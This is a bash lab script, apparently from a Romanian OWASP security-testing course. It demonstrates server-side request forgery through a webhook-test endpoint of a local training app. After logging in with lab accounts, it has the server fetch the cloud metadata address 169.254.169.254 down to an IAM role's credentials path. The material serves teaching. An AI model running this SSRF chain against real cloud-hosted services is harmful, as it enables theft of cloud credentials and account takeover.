#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 7 · SSRF prin testul de webhook: serviciul (fals) de metadata cloud și credențialele IAM
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
source "$HERE/tools/s7_lib.sh"
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'ADMIN=$(login admin@alpha.finpulse.test '\''Admin#2026'\'')'
step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'TOKEN=$ADMIN webhook '\''http://169.254.169.254/latest/meta-data/'\'''
step 'TOKEN=$ADMIN webhook '\''http://169.254.169.254/latest/meta-data/iam/security-credentials/'\'''
step 'TOKEN=$ADMIN webhook '\''http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'\'''
step 'webhook '\''http://169.254.169.254/latest/meta-data/'\'''
